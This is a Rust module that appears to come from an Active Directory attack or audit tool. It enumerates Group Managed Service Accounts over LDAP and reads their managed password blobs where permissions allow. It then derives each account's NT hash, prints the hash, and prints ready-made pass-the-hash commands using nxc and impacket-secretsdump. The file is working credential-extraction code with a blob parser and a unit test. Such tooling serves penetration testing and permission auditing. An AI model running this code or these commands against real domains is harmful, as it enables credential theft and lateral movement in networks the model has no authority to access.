use super::*;

/// Group Managed Service Account (gMSA) password detection.
///
/// gMSA accounts store their password in `msDS-ManagedPassword` as a MSDS-MANAGEDPASSWORD_BLOB.
/// The blob contains a variable-length, NUL-terminated UTF-16LE current password.
///
/// If the current user has read access to `msDS-ManagedPassword`, they can extract the NT hash
/// and use it for Pass-The-Hash without cracking.
///
/// Reference: https://cube0x0.github.io/Misconfigured-Permission-On-GMSA/ (HTB Object writeup)
pub async fn check_gmsa(ldap: &mut LdapClient, out: &Output) -> (Vec<String>, Vec<GmsaPassword>) {
    // Phase 1: Enumerate gMSA accounts without requesting msDS-ManagedPassword
    // (requesting it triggers an operational error on Samba without a KDS root key)
    let enum_entries = match ldap
        .search_paged(
            "(|(objectClass=msDS-GroupManagedServiceAccount)(msDS-ManagedPasswordInterval=*))",
            vec![
                "sAMAccountName",
                "distinguishedName",
                "msDS-GroupMSAMembership",
            ],
        )
        .await
    {
        Ok(e) => e,
        Err(e) => {
            out.warn(&format!("gMSA enum failed: {}", e));
            return (vec![], vec![]);
        }
    };

    // Filter to only $ accounts (gMSA always end in $)
    let enum_entries: Vec<_> = enum_entries
        .into_iter()
        .filter(|e| {
            attr_first(e, "sAMAccountName")
                .map(|n| n.ends_with('$'))
                .unwrap_or(false)
        })
        .collect();

    if enum_entries.is_empty() {
        out.ok("gMSA: no Group Managed Service Accounts found in domain");
        return (vec![], vec![]);
    }

    // Phase 2: Fetch msDS-ManagedPassword separately per account (may fail if not readable)
    let entries = enum_entries;

    let accounts: Vec<String> = entries
        .iter()
        .filter_map(|e| attr_first(e, "sAMAccountName").map(|s| s.to_string()))
        .collect();

    out.info(&format!("gMSA: {} account(s) found", accounts.len()));

    let mut readable: Vec<GmsaPassword> = Vec::new();

    for entry in &entries {
        let name = match attr_first(entry, "sAMAccountName") {
            Some(n) => n.to_string(),
            None => continue,
        };
        let dn = entry.dn.clone();
        if dn.is_empty() {
            continue;
        }

        // Fetch msDS-ManagedPassword separately - it's a computed binary attribute
        // that may return an operational error if KDS root key is missing
        let pass_entry = ldap
            .search_one(&dn, "(objectClass=*)", vec!["msDS-ManagedPassword"])
            .await;
        let blob = zeroize::Zeroizing::new(
            pass_entry
                .ok()
                .and_then(|v| v.into_iter().next())
                .and_then(|e| {
                    e.bin_attrs
                        .get("msDS-ManagedPassword")
                        .and_then(|v| v.first())
                        .cloned()
                })
                .unwrap_or_default(),
        );

        if blob.is_empty() {
            // Not readable with current creds
            continue;
        }

        let Some(pass_bytes) = current_password_utf16(&blob) else {
            out.warn(&format!("gMSA {}: malformed managed password blob", name));
            continue;
        };

        // Compute NT hash = MD4(UTF-16-LE password bytes) using kerberos crypto
        let nt = crate::kerberos::rc4_md4_hash(pass_bytes);
        let nt_hex = hex::encode(&nt);

        out.critical(&format!(
            "gMSA READABLE: {} - NT hash derivable, use for PTH",
            name
        ));
        out.critical(&format!("  NT hash: {}", nt_hex));
        out.finding(
            "  PTH:",
            &format!(
                "nxc smb <target> -u '{}' -H '{}' --local-auth",
                name, nt_hex
            ),
        );
        out.finding(
            "  PTH:",
            &format!(
                "impacket-secretsdump -hashes ':{}' '{}@<target>'",
                nt_hex, name
            ),
        );

        readable.push(GmsaPassword {
            sam_account_name: name,
            nt_hash: nt_hex,
        });
    }

    if readable.is_empty() && !accounts.is_empty() {
        out.warn(&format!(
            "gMSA: {} account(s) found but msDS-ManagedPassword not readable with current creds",
            accounts.len()
        ));
        out.info("  Readable by members of msDS-GroupMSAMembership - check group membership");
    }

    (accounts, readable)
}

/// Return only the current password bytes, excluding the UTF-16 NUL terminator.
/// Offsets are relative to the start of the 16-byte blob header.
fn current_password_utf16(blob: &[u8]) -> Option<&[u8]> {
    if blob.len() < 16 {
        return None;
    }
    let length = u32::from_le_bytes(blob[4..8].try_into().ok()?) as usize;
    if length < 16 || length > blob.len() {
        return None;
    }
    let current = u16::from_le_bytes(blob[8..10].try_into().ok()?) as usize;
    if current < 16 || current >= length {
        return None;
    }
    let mut end = length;
    for field in [10..12, 12..14, 14..16] {
        let offset = u16::from_le_bytes(blob[field].try_into().ok()?) as usize;
        if offset > current && offset < end {
            end = offset;
        }
    }
    let data = blob.get(current..end)?;
    let terminator = data
        .as_chunks::<2>()
        .0
        .iter()
        .position(|pair| pair == &[0, 0])?
        * 2;
    (terminator > 0).then_some(&data[..terminator])
}

#[cfg(test)]
mod tests {
    use super::current_password_utf16;

    #[test]
    fn managed_password_uses_header_offset_and_variable_length() {
        let password: Vec<u8> = "Ab!".encode_utf16().flat_map(u16::to_le_bytes).collect();
        let mut blob = vec![0u8; 16];
        blob.extend_from_slice(&password);
        blob.extend_from_slice(&[0, 0]);
        blob.extend_from_slice(&[1; 8]);
        let length = blob.len() as u32;
        blob[0..2].copy_from_slice(&1u16.to_le_bytes());
        blob[4..8].copy_from_slice(&length.to_le_bytes());
        blob[8..10].copy_from_slice(&16u16.to_le_bytes());
        blob[12..14].copy_from_slice(&24u16.to_le_bytes());
        assert_eq!(current_password_utf16(&blob), Some(password.as_slice()));
        blob[8..10].copy_from_slice(&500u16.to_le_bytes());
        assert_eq!(current_password_utf16(&blob), None);
    }
}
